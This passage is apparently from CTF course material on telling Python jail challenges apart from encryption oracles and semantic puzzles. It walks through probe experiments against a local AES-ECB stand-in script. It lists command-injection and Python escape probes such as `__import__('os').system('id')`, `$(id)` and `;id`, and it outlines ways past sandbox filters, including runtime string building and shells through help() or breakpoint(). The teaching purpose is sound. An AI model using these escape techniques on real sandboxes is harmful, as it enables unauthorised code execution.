> Send two payloads that are **semantically identical but textually different** — a minimal pair. For example, one spelling a suspect token directly (`os`), and one building the same string at runtime from parts that never appear together in your source (`'o'+'s'`), or via `getattr`/indirection instead of a dotted literal. If the direct spelling is rejected but the reconstructed one runs, the filter is a **textual/string scan over your source**, not an AST- or bytecode-level check — which tells you the entire remaining problem is about representation, not about defeating a real sandbox. That's exactly what the flag name confirms after the fact: "unclean input" describes a scanner that trusted surface text, not a jail that actually restricted capabilities. The missing step is the discriminating experiment that tells you *which dimension* (encoding/representation vs. genuine capability boundary) you're actually fighting — guessing a bypass before running it risks burning your byte budget and timeout on the wrong theory.

---

### Boundary Conditions & Failure Modes

- **The jail hypothesis is right, but far deeper than a filter-order bug.** A 2022 pyjail worth knowing about as a ceiling case ran CPython 3.10 with `{'__builtins__': None}`, ASCII-only input, banned double underscores, *and* PEP 578 audit hooks watching for dangerous operations — a configuration so restrictive that only one of 428 teams solved it, requiring frame-object introspection to recover builtins and then a `marshal`/code-object trick to get arbitrary memory access before any shell was possible. If your first two boundary probes show audit-hook-style instrumentation, heavy introspection requirements, or a filter that survives every encoding trick you throw at it, that's your signal to stop guessing and go read every public technique for *that specific* jail style rather than keep probing blind — recognize when you're in that tier early, because it is not solvable with the filter-order-gap class of trick from the worked example. [github](https://github.com/maple3142/My-CTF-Challenges/blob/master/TSJ%20CTF%202022/Just%20a%20pyjail/README.md)
- **Two dead ends, not an open-ended search.** In the worked example, confirming the jail hypothesis was probe #1, mapping the filter was probe #2 — by the time you're past two negative results, you should already be reconsidering whether "jail" is even the right dimension, not trying a third flavor of the same bypass.
- **Timebox.** For a novice: no more than 5–10 minutes replaying memorized bypasses before you force yourself to run an explicit, cheap boundary probe (`print(globals())`, `dir()`, a length/charset test). If the probe itself takes longer than that to design, you've picked an expensive first experiment — pick a cheaper one.
- **The title is marketing, not ground truth.** A challenge can be named "jail" and still resolve as RE (as above), or be named generically and still be a jail. Don't let the label foreclose the other dimensions in your hypothesis set (encoding, state, timing, semantics).
- **A shell is a primitive, not a win condition.** Always check whether the artifact defines its own separate goal (a flag file with permissions you don't have, a function check, an env var) before declaring done.

---

### Exit Check (Unassisted Problem & Transfer)

> [!question] Unassisted Problem  
> You connect to a retired `nc` challenge labeled `basic-pyjail`. It echoes `>>>`  and accepts one line of input per connection; the brief only says "no imports, no dunders." Before typing anything resembling a bypass, what is the single cheapest experiment you run, and what does each possible outcome tell you?

> [!check]- Answer & Why  
> Send something that reveals scope without attempting escape: `print(dir())` or `print(globals())`. Three outcomes, three different next moves:
>
> - It returns a rich globals dict with modules already imported (as in the Entry Prediction example) → your path is building a payload from what's already bound, no `import` needed.
> - It returns almost nothing (`['__builtins__']`-style minimal scope) → you're in restricted-builtins territory and need the frame/generator-introspection family of techniques from CTF06, not a simple name trick.
> - It returns an error or nothing at all → the prompt may not be a live Python `exec` at all; reconsider the hypothesis set (is this state-dependent, or a static string filter like the Faded Example, rather than genuine capability restriction?).  
>   The point is the same as the worked example: the probe is cheap, reusable across all three branches, and comes *before* any bypass attempt.

> [!question] Novel Transfer Case  
> A different retired challenge, `noparensjail`, bans the literal `(` character in your input. Before reaching for any pyjail bypass list, what hypothesis should you hold alongside "this is a jail," and what cheap probe discriminates between them?

> [!check]- Answer & Why  
> Hold open the possibility that the filter is purely **textual** (it scans your source string for the character `(`) rather than a true capability restriction — the same representation-vs-capability split as the Faded Example, just on a different character. The cheap discriminator: send a construct that *calls* a function without ever typing `(` in your source at all (Python permits several such forms) and see whether it executes. If it runs, you've confirmed a textual scan, and the remaining problem is finding the shortest parenthesis-free path to full execution — public writeups on this exact challenge style converge on `help()`-adjacent full-code-execution primitives (`help()`'s pager, or the `breakpoint()` builtin dropping into a debugger) as the shortest known route once builtins are reachable,with help() able to spawn a shell through its pager when a sufficiently long topic is requested, and breakpoint() defaulting to pdb.set_trace(), both reachable without further parentheses once other restrictions are cleared rather than something you need to rediscover from scratch. If it does *not* run even without `(`, you're facing a deeper AST/bytecode-level restriction, and you escalate toward the heavier CTF06 introspection techniques instead of more character tricks. [github](https://gist.github.com/RobinJadoul/90e4d3fb65b29db1b6f8eaee26b89983)

---

### Retention Anchors

- **Trigger:** any misc artifact that hands you a shell, REPL, or restricted-`exec` prompt — before your hands move toward a memorized bypass, run one cheap probe that reveals *this* instance's specific boundary.
- **Invariant:** a shell or execution primitive is a tool, not the goal. Always check whether the artifact defines its own separate win condition that may require a second, different hypothesis (often RE on the jail's own source) layered on top of the escape.
- **Error trap:** treating the word "jail" (or "sandbox," "escape me") in a title as confirmation rather than as one hypothesis among representation, encoding, state, timing, and semantics.
- **Carried-forward tools, reordered:** your CTF06 primitive recall and CTF08 RE triage both still apply — the only change is that probing the boundary now comes *before* recall-and-apply, not after a failed guess.
- **Budget discipline:** two uninformative probes is your cue to re-open the hypothesis set, not to try a third variant of the same guess.

## Failed Path: Mistaking a Semantic Puzzle for a Jail

## Failed Path: Mistaking a Semantic Puzzle for a Jail

**The scenario.** This is a teaching reconstruction. I am not claiming any real competitor made this mistake. Imagine the category tag is stripped off UTCTF 2020's *Random_ECB*. All you have is a netcat target, and the writeup shows it printing this prompt:

```
Input a string to encrypt (input 'q' to quit):
```

Your last two units were jails (CTF06 and ch04.it02). A prompt that waits for text looks like a jail's REPL (read-eval-print loop, a prompt that runs what you type), so you form **Hypothesis 1: this is a jail.** You send the standard first payload, `__import__('os').system('id')`.

**What comes back** (from the local stand-in built below, not the retired server):

```
Here is your encrypted string, have a nice day :)
affcd327c039a508…   (128 hex characters)
```

**The evidence that kills Hypothesis 1:**

- No `uid=` line appeared, so no command ran.
- No Python traceback and no "forbidden character" message appeared. A jail usually shows one of those when your input hits its filter.
- The reply is pure hex, and its length changes when your input length changes.

**The wrong turn this invites.** You keep trying payloads: `().__class__.__mro__`, then `;id`, then `$(id)`. This is the second misconception, "my payload failed, so it must be a hardened jail." Each extra payload adds no information, because a service that never interprets your input gives hex for every one of them. Fifteen minutes disappear into escape tricks for a sandbox that does not exist.

**The repair.** Before trying to break the boundary, test whether the service interprets your input at all.

---

### Advance Organizer

You already own a map of misc dimensions: representation, encoding, state, timing, and semantics. Ch04.it01 taught you to treat a black-box function as a semantic puzzle. Ch04.it02 taught you to treat a jail as one hypothesis rather than the destination. This unit joins the two. It covers the case where the same-looking prompt could be either one, and the one cheap test that splits them.

Two new terms:

- **Interactive-prompt misread:** reading "a prompt waits for my text" as "a shell or interpreter is behind it."
- **Jail/semantic-puzzle confusion signature:** the set of surface features the two share (prompt, restricted-looking input, echoed output) together with the one feature that differs.

---

> [!question] Entry Prediction  
> A service prints `Input a string to encrypt:`. You send the six characters `"A"*20` (quote, A, quote, star, 2, 0). You then send the twenty-character string `AAAAAAAAAAAAAAAAAAAA` in a separate session. **Predict:** if the service evaluates input as Python, will the two replies look the same or different? If it only processes your characters as data, will they look the same or different?

> [!check]- Answer & Why  
> **Evaluator:** the same, since both spellings are the value "twenty A's" once interpreted. **Data processor:** different, since the inputs have different *bytes* (6 vs 20 characters), and a transform's output tracks its input bytes. Everything below depends on this one asymmetry. Interpreters respond to meaning; transforms respond to bytes.

---

### Intuition to Formalism (Concreteness Fading)

**Concrete: two vending machines.** One has a coin slot and a keypad that runs *any* instruction you key in. The other only dispenses what its fixed recipe says. Both have a keypad, so you cannot tell them apart by the keypad. You can tell them apart by pressing `1+1` versus `2`. A machine that computes will treat them identically. A machine that only copies your keystrokes will not.

**Representational: the decision as a diagram.**

```mermaid
flowchart TD
  A["Interactive prompt, no category label"] --> B["Boundary probe: send 3 code or shell metacharacter strings"]
  B --> C{"Any trace of interpretation? error text, rejection message, command output"}
  C -->|yes| D["Jail hypothesis stays alive: map the filter next"]
  C -->|no, hex or echo only| E["Meaning-vs-bytes test: same value, two spellings"]
  E --> F{"Same observable for both spellings?"}
  F -->|yes| D
  F -->|no| G["Semantic transform hypothesis: probe lengths, repeats, minimal pairs"]
```

**Abstract invariant.** A jail is defined by an *interpreter behind the prompt* that you are trying to get past. A semantic puzzle is defined by a *fixed function behind the prompt* that you are trying to model. The **meaning-vs-bytes test** separates them. Send the same value in two spellings. An interpreter collapses them, and a function does not.

---

#### Worked Example: Running the Test Yourself

**Environment.** I ran this in an Ubuntu 24.04.5 LTS container with Python 3.12.3 and pycryptodome 4.7.0. I did not run it on Kali or Debian, but nothing in the script is distro-specific [Unverified on Kali]. No licensed tool is needed. The target is a **local stand-in**, not the retired server, which may no longer be reachable [Unverified]. I modeled it on the `encryption_oracle()` snippet published in the zst-ctf UTCTF 2020 writeup. The key and flag are placeholders I chose.

```bash
pip install pycryptodome --break-system-packages   # Kali/Debian: a venv works too [Unverified]
cat > oracle_standin.py << 'EOF'
import sys
from random import getrandbits
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
KEY = b"0123456789abcdef"
FLAG = b"utflag{placeholder_not_real}"   # 28 bytes, NOT the real flag
def encryption_oracle(plaintext: bytes) -> str:
    b = getrandbits(1)
    data = pad((b"A" * b) + plaintext + FLAG, 16)
    return AES.new(KEY, AES.MODE_ECB).encrypt(data).hex()
while True:
    print("Input a string to encrypt (input 'q' to quit):", flush=True)
    line = sys.stdin.readline().rstrip("\n")
    if line == "q" or line == "":
        break
    print("Here is your encrypted string, have a nice day :)")
    print(encryption_oracle(line.encode()), flush=True)
EOF
```

**Step 1: Boundary probe before bypass.** You map what the prompt does with code-shaped input before trying to defeat anything.

```bash
printf '%s\n' "__import__('os').system('id')" '$(id)' ';id' 'q' \
| python3 oracle_standin.py | grep -E '^[0-9a-f]+$' | awk '{print length($0), substr($0,1,16)}'
```

Observed on this run:

```
128 affcd327c039a508
96 0574e5c40fc119d5
64 62c6a55c16bb2bb9
```

All three are hex only: no command output, no error, no rejection. Re-running changes the digits and sometimes the length. The stand-in has a random coin flip built in, and §Mechanism explains how to read it.

**Step 2: Meaning-vs-bytes test.** Choose the minimal pair `"A"*20` (6 bytes) and `AAAAAAAAAAAAAAAAAAAA` (20 bytes), repeated five times each so a random effect cannot fake the result.

```bash
for i in 1 2 3 4 5; do printf '%s\nq\n' '"A"*20' | python3 oracle_standin.py | grep -E '^[0-9a-f]+$' | awk '{print "expr-spelling    len(hex)=" length($0)}'; done
for i in 1 2 3 4 5; do printf '%s\nq\n' 'AAAAAAAAAAAAAAAAAAAA' | python3 oracle_standin.py | grep -E '^[0-9a-f]+$' | awk '{print "literal-spelling len(hex)=" length($0)}'; done
```

Observed: `expr-spelling len(hex)=96` on all five trials, `literal-spelling len(hex)=128` on all five. The spellings differ and are stable across trials, so the service responds to bytes. **Verdict: not a jail.**

**Why this experiment and not the alternatives.** More jail payloads have an elimination count of zero. Both hypotheses predict "no visible effect" for most of them. Static RE (CTF08) has nothing to work on, because the writeup's challenge box shows only a netcat target. The minimal pair is a single send that the two hypotheses predict differently.

**Step 3: Say what the transform is.** Sweep the input length and watch the output length.

Observed for inputs of n repeated `A` characters, 6 trials each, summarized: n=1–2 gives 32 bytes; n=3 gives 32 or 48; n=4–18 gives 48; n=19 gives 48 or 64; n=20–21 gives 64.

The size rises in jumps of exactly 16 bytes. That is the CTF01 recognition signature: a block cipher with padding. The "32 or 48" and "48 or 64" rows are one-byte shifts at the block boundaries. Sending `hello` four times produced two distinct first blocks, each twice. That is consistent with a one-bit coin flip rather than hidden state [Inference, only four samples].

**Timebox for a novice:** 15 minutes for Steps 1–3. **Stop condition:** if after 10 minutes you cannot say in one sentence whether the service *interprets* your input or only *processes* it, go back to the artifact triage checklist and re-read the prompt, the banner, and any provided files.

---

#### Faded Step A

> [!question] Faded Step A  
> The probe in Step 1 returned only hex for `;id`. A teammate says, "The shell filters semicolons, so it must be a jail." Name the one feature of the output that this theory cannot explain, and the next experiment.

> [!check]- Answer & Why  
> A filter would show *something*: a rejection message, an error, a blocked request. Here the metacharacter was accepted and silently encrypted along with everything else, so there is no filter behavior to explain. The next experiment is the meaning-vs-bytes test, because it separates the two hypotheses where more payloads cannot.

#### Faded Step B

> [!question] Faded Step B  
> You run the minimal pair and get **identical** output for both spellings. What does the *original* jail hypothesis now predict about what you should try next, and what has changed since Step 1?

> [!check]- Answer & Why  
> Interpretation is confirmed, so the jail hypothesis stays alive and you return to the CTF06 job: map the filter's boundary (which characters, which builtins) before attempting a bypass. Step 1 had no sign of interpretation. Now you have positive evidence of it, which is the only thing that licenses the escape-primitive recall.

---

### First-Principles Mechanism & Misconceptions

**Why the test works.** A jail's service reads your text, *evaluates it* (runs it through a Python interpreter or shell), and prints the result. Evaluation maps many spellings to one value, so `"A"*20` and twenty literal `A`s collapse. A transform service never evaluates. It feeds your raw bytes into a fixed function, so any change in bytes can change the output.

**Boundary conditions (where the test misleads):**

- A hybrid can do both. Securinets Quals 2025's *easy-jail* echoes your input and prints a shifted mapping of it, yet the writeups describe a restricted Python environment guarding a `ProtectedFlag` object [Inference from two writeups]. Echo-and-transform is *not* proof of "no jail."
- Hidden randomness can look like a hidden evaluator. A random prefix gives you two possible outputs for one input. Repeat the trial before you read anything into one run.

**Misconception 1: "Any interactive prompt that restricts input is a sandbox jail."**

- *Predict:* a prompt restricting you to text input means interpretation.
- *Refute:* Random_ECB restricts nothing and interprets nothing, and the same prompt shape appears in both services. Shape is shared; interpretation is the difference.
- *Repair:* the surface feature is "prompt that merely echoes or transforms input, with no shell behind it." Test for interpretation, not for prompt shape.

**Misconception 2: "If the obvious payload fails, it is an unusually hardened jail."**

- *Predict:* failure means a stronger wall.
- *Refute:* a hardened jail still *reacts*: it rejects, errors, or times out. A service that returns well-formed hex for `$(id)` is not blocking anything.
- *Repair:* a failed payload is evidence about *dimension*, not defense strength. Re-run the hypothesis set.

**Defender's view.** A real jail hands you an evaluator, so the defensive signature is any `eval`/`exec` on user input. A chosen-plaintext oracle hands you ciphertext, and the weakness is the mode: ECB leaks repeated blocks, so an authenticated mode such as GCM is the standard fix [general cryptographic practice].

---

### Contrasting Cases

| Case (retired, public) | Surface | Interpreted? | Deciding artifact | Verdict |
| --- | --- | --- | --- | --- |
| NullCTF 2025 *ABCDEF* | Prompt, a-f alphabet filter | Yes: the writeup says input is fed to `eval` | Octal escapes in string literals are processed (`\147` becomes `g`) | **Jail** |
| Securinets Quals 2025 *easy-jail* | Banner names a charset; echo plus shifted line | Yes, per the writeups [Inference] | Mapping shifts after each input; `ProtectedFlag` wrapper | **Jail plus state dependence** |
| UTCTF 2020 *Random_ECB* | Prompt "Input a string to encrypt" | **No** | Output length tracks bytes in 16-byte steps | **Semantic transform (oracle)** |

**Reading the table.** The first two rows are why you cannot drop the jail hypothesis on prompt shape alone. The third is the non-example: same prompt-and-echo look, no evaluator. State dependence (easy-jail's shifting map) and non-determinism (Random_ECB's random prefix) are different dimensions that can both disguise the interpretation question, so you separate them by repeating trials.

---

### Exit Check (Unassisted Production)

> [!question] Mechanism recall  
> In two sentences, state what the meaning-vs-bytes test sends, and what each hypothesis predicts.

> [!check]- Answer & Why  
> It sends one value in two spellings (for example `"A"*20` and twenty literal `A`s). A jail, which evaluates input, predicts the same observable for both. A semantic transform, which processes bytes, predicts different observables. The test works because evaluation collapses spellings and byte processing cannot.

> [!question] Discrimination  
> A service prints `>` , echoes your input, then prints a second line that differs from it. You send `1+1` and `2` and get different second lines. Jail or transform? What would still make you hesitate?

> [!check]- Answer & Why  
> Transform is favored: two spellings of the same value gave different outputs, so the service responds to bytes. You should still hesitate because of the hybrid case. A jail with a state-shifting mapping (easy-jail's pattern) can also give different output for repeated identical input. Repeat each input several times, and check whether the differences follow the input or the call count.

> [!question] Novel transfer  
> A prompt says `Enter a word:`. Every reply is the same length as your input, and `abc` returns a different string than `cba`. Name your first two experiments and the hypothesis each one splits.

> [!check]- Answer & Why  
> First, send the same input three or more times, to split "deterministic function" from "state dependence or randomness." Second, send the meaning-vs-bytes pair, to split "interpreter" from "byte-level function." Equal-length output and order sensitivity already argue against block-cipher padding, so the likely story is a position-dependent character transform [Inference]. You still need the minimal-pair designs from ch04.it01 to model it.

> [!question] Spiral link (ch04.it02)  
> Ch04.it02 taught "boundary-probe-before-bypass." Where did this unit apply it, and what did the probe tell you?

> [!check]- Answer & Why  
> Step 1 sent three metacharacter strings to see how the service reacted before trying any escape. The reaction was uniform hex with no error and no rejection, which showed there was no visible boundary to bypass. That absence is what moved you from the jail branch to the transform branch.

---

### Retention Anchors

- **Primitives.** A jail is an interpreter behind a prompt. A semantic puzzle is a fixed function behind a prompt. The meaning-vs-bytes test: same value, two spellings, compare observables.
- **Causal edges.** Interpretation collapses spellings, so the outputs match. Byte processing preserves differences, so the outputs differ. 16-byte output steps imply a block cipher with padding.
- **Refuted misconceptions.** (1) A restricting prompt is not proof of a jail. (2) A failed payload means "wrong dimension," not "harder jail." (3) Echo-and-transform does not rule out a jail, because hybrids exist.
- **Habit.** Map the boundary before bypassing it. Repeat trials before reading anything into a single output.

## Chapter 4 Synthesis: Semantic Transforms and the Jail Synthesis

This chapter taught one habit from three angles: **before you act on a hypothesis, run a cheap probe that tells you which hypothesis you are in.** The semantic-transform unit gave you the probing method (minimal pairs, rules that predict). The jail unit gave you the ordering (probe the boundary *before* recalling a bypass). The failed-path unit gave you the discriminating test (meaning vs. bytes) and the humility rule (a restricting prompt is not proof of a jail).

### Cross-Unit Mental Model Map

```mermaid
flowchart TD
    A["Misc artifact with a prompt<br/>(title or banner may mislead)"] --> B["Hypothesis set:<br/>representation, encoding, state,<br/>timing, semantics, jail"]
    B --> C["Cheap probes FIRST:<br/>repeat trials, meaning-vs-bytes test,<br/>boundary map"]

    C --> D{"Same input,<br/>same output<br/>every time?"}
    D -- "No" --> S["State or timing<br/>leave the semantic procedure"]
    D -- "Yes" --> E{"Two spellings of the<br/>same value give<br/>the same output?"}

    E -- "Yes: interpretation<br/>collapses spellings" --> J["Interpreter behind a prompt<br/>jail hypothesis is live"]
    E -- "No: byte processing<br/>preserves differences" --> F["Fixed function behind a prompt"]

    J --> J1["Map the boundary<br/>one probe: what is blocked?"]
    J1 --> J2["Recall escape primitives<br/>(CTF06 tools)"]
    J2 --> J3["Shell or exec is a TOOL,<br/>not the goal"]
    J3 --> J4{"Does the artifact define<br/>a separate win condition?"}
    J4 -- "Yes" --> J5["Second hypothesis:<br/>RE the jail source (CTF08 triage)"]

    F --> G{"Output length<br/>vs input length"}
    G -- "Shorter, not ASCII<br/>or lossy collisions" --> H["Semantic transform:<br/>pairing, packing, counting"]
    G -- "Steps of 16 bytes<br/>with padding" --> K["Block cipher<br/>crypto hypothesis"]
    H --> H1["Minimal pairs:<br/>change exactly ONE thing"]
    H1 --> H2["Convert glyphs to numbers"]
    H2 --> H3["Write a rule"]
    H3 --> H4["Predict an UNSENT input<br/>probe the edge where rules diverge"]

    J1 -. "two uninformative probes" .-> B
    H4 -. "prediction fails" .-> B
    S -. "controlled" .-> C
```

**How to read the map.** The top half is the *decision layer* (which hypothesis am I in?), and the bottom half is the *work layer* (what do I do once I know?). The dotted arrows are the chapter's budget discipline: a failed prediction or two uninformative probes sends you back to the hypothesis set, not to a third variant of the same guess.

### Side-by-Side Discrimination Table

| Confusable pair | The tell for A | The tell for B | Cheapest discriminating test | Failure mode if you confuse them |
| --- | --- | --- | --- | --- |
| **Semantic transform** vs. **encoding** (base64, hex) | Output is *shorter* than input, or different inputs collide (information is lost) | Output is *longer* (encoders expand) and reversible (no collisions) | Compare lengths; send two inputs you suspect collide | Running base64 or hex tools on shorter output and getting garbage |
| **Semantic puzzle** (fixed function) vs. **jail** (interpreter) | Different spellings of the same value give *different* outputs: bytes are preserved | Different spellings give the *same* output: interpretation collapsed them | Send one value spelled two ways, compare observables | Throwing payloads at a function that has no boundary to escape |
| **Semantic transform** vs. **block cipher** | Small, structured steps (a position changes the output by a weighted amount) | Output grows in **16-byte steps** with padding; no human-readable arithmetic | Sweep input lengths 1 to 33 and watch the length of the output | Hunting for a simple arithmetic rule inside what is really a cipher |
| **Deterministic function** vs. **state or timing** | Repeating the same input gives the *same* output | Repeating the same input gives *different* outputs (or timing varies) | Send the identical input several times | Reading meaning into one noisy output; minimal pairs become meaningless |
| **Minimal pair** vs. **multi-change probe** | You changed exactly one thing, so any output change is attributable | You changed two things (for example, case *and* length) | Before sending, ask: "what is the one difference?" | Not knowing which change mattered |
| **Escape primitive** vs. **win condition** | Getting a shell or `exec` is the finish line *only if* the artifact says so | The artifact defines its own goal (a key, a check, a hidden value) that the shell merely helps with | Look for the stated objective *before* celebrating a shell | Having a shell and no flag; forgetting the second hypothesis (RE on the jail's source) |
| **Probe the boundary** vs. **recall a bypass** | One cheap probe reveals *this* instance's specific rules | A memorized payload works only on instances that match your memory | Run the probe first, recall second | Burning attempts on payloads the filter was built to block |
| **Easy-case agreement** vs. **a real rule** | `a`, `b`, `c` fit your guess (many rules fit these) | The rule correctly *predicts an input you have not sent*, especially at an edge | Pick the input where your candidate rules disagree and send that | Declaring victory early and being wrong on the first hard input |

### Interleaved Practice Set

> [!question] **Problem 1: Two services, one prompt style**  
> Two services greet you with the same restricting banner: `Restricted console. Enter a value.` You send the same number spelled three ways, twice each (repeat trials, so you know the outputs are stable).
>
| Input | Service A | Service B |
| --- | --- | --- |
| `10` | `ok:10` | `3c` |
| `0xA` | `ok:10` | `91` |
| `0b1010` | `ok:10` | `7f` |
>
> (a) Classify each service. (b) What is your *next* move for each? (c) Service A prints a friendly `ok:` prefix. Does that prefix rule out a hybrid?

> [!check]- Answer & Why  
> **(a)** Service A is an **interpreter**: three spellings of ten collapsed to one value, which is what interpretation does. Service B is **byte processing** (a fixed function): the spellings produced three different outputs because the bytes differ and the function preserves differences.
>
> **(b)** For A, the jail hypothesis is live, so **map the boundary before bypassing it**: send one cheap probe to learn what this instance accepts or rejects (for example, a single non-numeric token), then recall your escape primitives. For B, there is no boundary to escape. Treat it as a black box: check repeat trials (already done), then compare input length to output length, then build minimal pairs.
>
> **(c)** No. Echo-and-transform behaviour does not rule out a jail, because hybrids exist. It only tells you the service wraps its result in a template. The spelling test is what carries the evidence.
>
> **Units blended:** failed-path (meaning vs. bytes, repeat trials), jail (boundary before bypass), semantic transform (black-box next steps).

> [!question] **Problem 2: The crash that says something**  
> A service takes a string and prints one character. You record:
>
| Input | Output (as a number) |
| --- | --- |
| `00` | 0 |
| `05` | 5 |
| `10` | 16 |
| `7` | *crash* |
>
> (a) Why is running a hex or base64 *decoder* on the output the wrong first move? (b) What does the crash on `7` tell you? (c) What rule do you propose, and which unsent input do you test to check it?

> [!check]- Answer & Why  
> **(a)** The output is **shorter** than the input (two characters in, one out). Encoders *expand* data, so shorter output is a signal of a semantic transform (pairing, packing, counting), not an encoding. This is the "tools on shorter output" error trap.
>
> **(b)** An odd-length crash is not a dead end. It tells you the **working unit is a pair of characters**. The service consumes input two at a time.
>
> **(c)** From `05`→5 and `10`→16, the first position is weighted 16 and the second is weighted 1, so the rule is *value = 16 × first + second*, reading each character as a hex digit. A one-position change moves the output by a large step (16) in one position and a small step (1) in the other, which is the "different weights" decision trigger. A rule is only real once it predicts something unsent, so test an input where candidate rules diverge: `2f` should give **47**, and `0a` should give **10**. If the service were reading only decimal digits, `2f` and `0a` would behave differently (error or something else).
>
> **Units blended:** semantic transform (weights, pairs, predict-then-probe), failed-path (don't decode shorter output).

> [!question] **Problem 3: You got the shell. Now what?**  
> The title says `escape me`. After careful probing of what the restricted `exec` blocks, you land a working shell. `ls` shows `jail.py`, a `README` that says `the gate opens when the key is entered`, and no flag file anywhere. A teammate says "we escaped, we're done." (a) Is the teammate right? (b) What is your next hypothesis and which earlier toolkit applies? (c) You tried two payload variants to read the flag and both were uninformative. What does the chapter say to do about a third?

> [!check]- Answer & Why  
> **(a)** No. A shell is a **tool, not the goal**. The artifact defines its own separate win condition (`the key is entered`), and the escape has not satisfied it.
>
> **(b)** A second hypothesis layered on top of the escape: the key is probably checked by logic inside `jail.py`, so you **reverse-engineer the jail's own source**. That brings back your **CTF08 RE triage** (read the checking function, find what transforms the input and what it is compared against). Notice this may itself be a semantic transform, so minimal pairs and predict-the-unsent-input apply to the key check too.
>
> **(c)** Do **not** try a third variant of the same guess. Two uninformative probes is the cue to **re-open the hypothesis set** (representation, encoding, state, timing, semantics), not to keep iterating inside one hypothesis.
>
> **Units blended:** jail (shell as tool, separate win condition, budget discipline), carried-forward CTF08 RE, semantic transform (key check as a function).

> [!question] **Problem 4: The steps that look like a function**  
> You expected a simple function, so you test input lengths. Outputs are 16 bytes for inputs of length 1 to 15, **32 bytes** for length 16, and still 32 bytes up to length 31. Sending the identical input `AAAA` three times returns identical output each time. (a) What do repeat trials let you do next? (b) What does the 16-byte stepping, including the jump *at exactly 16*, suggest? (c) Should you now craft jail payloads?

> [!check]- Answer & Why  
> **(a)** Identical outputs on repeat mean the service is **deterministic**, so state or timing is not the story and **minimal pairs are trustworthy** for further probing.
>
> **(b)** Steps of 16 bytes imply a **block cipher with padding**. The jump at exactly length 16 (not 15) is the padding signature: an input that already fills a block gets a whole extra block of padding. This is byte processing, not meaning, so a "find the arithmetic rule" approach (Problem 2 style) will mislead you here. Hand it to your crypto hypothesis.
>
> **(c)** No. A restricting prompt is not proof of a jail, and a failed or irrelevant payload would just mean you were in the wrong dimension. The evidence points to a fixed function, not an interpreter.
>
> **Units blended:** failed-path (16-byte steps imply block cipher, repeat trials before reading meaning), semantic transform (when the "pattern hunt" does not apply), jail (don't treat prompt style as confirmation).

### Novel Transfer Challenge

> [!question] **Scenario: "Sandbox Gate 9"**  
> You connect to a service with this banner:
>
> `SANDBOX GATE 9 (restricted). Enter a word whose score is exactly 100 to open the gate.`
>
> You repeat each input twice; the outputs are stable. You record:
>
| Input | Output |
| --- | --- |
| `a` | 1 |
| `b` | 2 |
| `c` | 3 |
| `ab` | 3 |
| `ba` | 3 |
| `abc` | 6 |
| `cab` | 6 |
| `zz` | 52 |
>
> (1) Which hypotheses are live, and is the word "SANDBOX" in the banner enough to start building escape payloads? (2) What rule fits the data, and what does the `ab`/`ba` result tell you that the `10`→16 result in a position-weighted puzzle would not? (3) Why is `a`, `b`, `c` alone not enough, and which inputs are your edge probes? (4) Write the input you would submit to open the gate and a *second* input that your rule also predicts. (5) If the first submission fails, what do you do?

> [!check]- Answer & Why  
> **(1)** Live hypotheses: **semantics** (a scoring function) is strongest; **jail** is only one hypothesis among several, because a banner containing "sandbox" or "restricted" is not confirmation. The outputs are stable (repeat trials done), so state and timing are unlikely. Before any payload, run a **boundary probe**, but the data already hints this is a fixed function, so do not start with escape primitives.
>
> **(2)** The rule fits as **score = sum of each letter's alphabet position** (a=1, b=2, … z=26). Check: `ab`=1+2=3, `abc`=6, `zz`=26+26=52. The key insight from `ab`/`ba` (and `abc`/`cab`): **order does not matter**, so positions carry *equal* weight here, unlike the 16-and-1 weights of a number built from digits. That tells you it is **counting/summing**, not packing digits into a number. Also, `ab` and `ba` *collide* on the same output, so the transform is lossy and cannot be an encoding (encodings are reversible).
>
> **(3)** Many rules fit `a`, `b`, `c` → 1, 2, 3. The traps are the easy cases, so probe where candidates diverge. `zz`→52 already rules out a wrap at 26 (52 mod 26 would be 0). Remaining edges to test with **minimal pairs** (change exactly one thing): `A` vs. `a` (case), a digit such as `1`, a space, and the empty input. Only after those do you know what the rule does *outside* lowercase letters.
>
> **(4)** The rule predicts `zzzv` → 26+26+26+22 = **100**. Because order is irrelevant, `vzzz` should also give 100, which is a free second prediction (and a further check on commutativity). Test your prediction with a probe *before* relying on it, or submit it directly since it costs one try.
>
> **(5)** Do not try a third variant of the same guess. Treat a failed prediction as information: either an edge behaviour you have not mapped (case, cap, length limit) or a wrong hypothesis. Re-open the hypothesis set, and if you obtain any shell or `exec`, remember it is a tool and the gate defines its own win condition (here, the score), which may require reading the checker's logic (RE) rather than escaping.
>
> **Units blended:** semantic transform (minimal pairs, glyphs to numbers, predict the unsent input, edge probes), jail (banner is a hypothesis not a destination, boundary before bypass, budget discipline, separate win condition), failed-path (meaning vs. bytes, repeat trials, lossy collisions rule out encodings).


# Cheapest Discriminating Experiments

## Ranking Hypotheses by Elimination Power: The Cheapest-Experiment Heuristic

## Ranking Hypotheses by Elimination Power: The Cheapest-Experiment Heuristic

### Advance Organizer

**Where this fits.** You already know how to take a file with no obvious category and write down a *hypothesis set*: a short list of "what could this be?" guesses, one per dimension (representation, encoding, state, timing, semantics). That was ch01.it04. You also know that progress means *counting hypotheses that die*, not guessing the winner (ch00.it03). This unit answers the next question: **you have five live hypotheses and a dozen possible tests. Which test do you run first?**

**The problem it solves.** Novices pick the test that *feels* most likely to hand them the flag, or the tool that sounds most thorough. Both habits waste the first hour of a Misc challenge. The fix is to price every candidate test in two numbers (human minutes, and how many hypotheses it removes whichever way it comes out) and run the best ratio first.

**Three ideas introduced here:**

1. **Cost-vs-elimination tradeoff**: every test has a price and a payoff, and you compare them together.
2. **Cheapest-first ordering**: among tests that remove the same number of hypotheses, the cheaper one goes first.
3. **Experiment ranking table**: the small table you write *before* running anything.

**Goal for this unit:** given a category-less artifact, build a hypothesis list, rank the tests, and resolve it with no more than two dead ends.

**Source of every artifact below.** Public archive `sajjadium/ctf-archives`, commit `5bc289a4df1304c05effa7dfe63635511b2f5afb` (the `main` branch when I fetched it). Both challenges are retired.

---

> [!question] Entry Prediction  
> You downloaded one file from a retired Misc challenge. It is about 1.4 KB, it opens as text, and it looks like this:
>
> 
>
```
;„¡Ⅎ┴Ɔ ǝɥʇ ɟo ʇsǝɹ ǝɥʇ ʎoɾuƎ„ ƎWWIפ
```
>
> You have exactly four possible first moves: **(a)** `file -i` on it, **(b)** write an interpreter for the language its file extension suggests, **(c)** run a password cracker against it, **(d)** run a whitespace-steganography extractor because some lines end in tabs. Before reading on, rank them first to last and say why.

> [!check]- Answer & Why  
